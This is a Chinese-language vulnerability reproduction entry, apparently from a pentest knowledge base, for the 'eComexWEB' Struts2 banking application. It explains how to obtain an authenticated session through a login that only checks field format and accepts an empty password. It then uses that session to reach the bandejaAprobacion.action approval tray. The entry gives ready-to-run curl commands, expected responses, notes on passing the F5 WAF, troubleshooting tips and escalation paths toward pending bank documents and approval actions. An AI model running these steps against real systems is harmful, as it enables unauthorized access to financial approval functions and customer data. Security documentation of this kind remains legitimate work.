# eComexWEB 审批托盘 bandejaAprobacion.action 仅会话级鉴权（越权可达审批面）

## 0. 定位与指纹
- 入口：`https://<HOST>/eComexWEB/bandejaAprobacion.action`
- 技术栈：遗留 Struts2（`*.action`），西语界面
- WAR 内 `bandejaAprobacion.jsp`(3892B) 由 `struts.xml` 映射：
  `action name="bandejaAprobacion" class="com.ecomex.web.actions.ConsultaSolicitudesAction" method="bandejaAprobacion"`
- 成功页特征：`<title>Bandeja de Aprobacion</title>` + `Seleccione la solicitud para Aprobar` + solicitudes 表格 + `aprobadoresFormateados` 列

## 1. 前置条件
1. 公网可达 `https://<HOST>/eComexWEB/`（本例位于 F5 ASM 之后，login/业务路径放行，无需绕 WAF）
2. **先取得一个已认证会话**：`login.action` 只校验字段格式（`usuario` 纯数字、`cuit`/`cuil` 11 位），空口令即签发。
   详见 kb 条目 `ecomexweb-login-format-only-anon-session-auth-bypass`（id=1076）。
3. 任意纯数字 usuario（示例 1009）+ 任意 11 位 cuit/cuil，无需真实客户/无需校验位正确
4. 本机挂代理时必须 `curl --noproxy '*'`（Python `trust_env=False`）
5. 限速 ≥3s/请求；**全程只读**，不要触发审批/驳回/提交

## 2. 复现步骤

### 步骤 1：格式登录拿已认证会话
```bash
curl -sk --noproxy '*' -c ck.txt \
  'https://<HOST>/eComexWEB/login.action'

curl -sk --noproxy '*' -b ck.txt -c ck.txt \
  --data 'usuario=1009&cuit=20111111112&cuil=20111111112&action:validarAcceso=Generar+Sesion' \
  'https://<HOST>/eComexWEB/login.action'
```
期望：`200`、约 1158B、`<title>eComex - Consultas</title>`，会话进入已认证态。

### 步骤 2：带会话访问审批托盘
```bash
curl -sk --noproxy '*' -b ck.txt \
  -w '\n[%{http_code} %{size_download}]\n' \
  'https://<HOST>/eComexWEB/bandejaAprobacion.action'
```
期望：`200`、约 2564B、`<title>Bandeja de Aprobacion</title>`，
正文含 `Seleccione la solicitud para Aprobar`，并渲染 solicitudes 表格与 `aprobadoresFormateados` 列。
伪会话身份通常不是审批人，故列表为空——属预期，不是失败。

### 步骤 3：匿名负控（证明门槛只是"有会话"）
```bash
curl -sk --noproxy '*' \
  -w '\n[%{http_code} %{size_download}]\n' \
  'https://<HOST>/eComexWEB/bandejaAprobacion.action'
```
期望：`200`、**33B**、`<h1>Acceso No Autorizado</h1>`。

## 3. 判据
| 观察 | 结论 |
|---|---|
| 带伪会话 → `Bandeja de Aprobacion` 标题 + 审批表格骨架 | 审批 servlet 被会话闸放行 |
| 无 Cookie → 33B `Acceso No Autorizado` | 放行确因会话，而非页面匿名可读 |
| 页面无「无权限/角色不足」字样，仅渲染空表 | 角色过滤在 Action 内按会话身份做，servlet 层只查会话存在性 |
| 空 solicitudes 列表 | 当前会话不是合法 aprobador，未取到待批单据（如实边界） |

## 4. 利用边界（不要夸大）
- 本条确认的是**功能级缺失鉴权 + 门禁粒度仅为会话**，不是"已看到他人待批单据"。
- 当前会话身份非审批人，列表为空；**未观察到任何实际待批单据数据，也未执行任何审批动作**。
- 升级路径（未验证到数据层）：若能获得一枚真实审批人（aprobador）身份的会话，或找到按 usuario 切换会话身份/伪造审批人属性的缺口，则该托盘将直接暴露待批银行单据与审批动作。
- 与同族条目的关系：
  - 会话来源 → kb#1076（login 仅格式校验签发会话）
  - 同应用数据面 → kb#1080（任意 Nro Cliente 客户清算数据）、kb#1082（updateFormulario/duplicaFormulario 写动作）
  - 本条是**审批面**入口，比登录页更接近银行审批动作。

## 5. 常见失败原因
- 步骤 2 也返回 33B：Cookie 未带上 / 步骤 1 未登录成功（title 不是 `eComex - Consultas`）/ 登录后 JSESSIONID 轮换仍用旧值
- 步骤 1、2 返回 403 或固定长度拦截页：被前置 F5 ASM 拦，不是应用不存在
- 假 200/假正文：忘记 `--noproxy '*'` 或 requests 未设 `trust_env=False`
- 把空列表当成"漏洞不存在"：先做步骤 3 负控对照，标题与 33B 都对上即成立（只是数据层受限）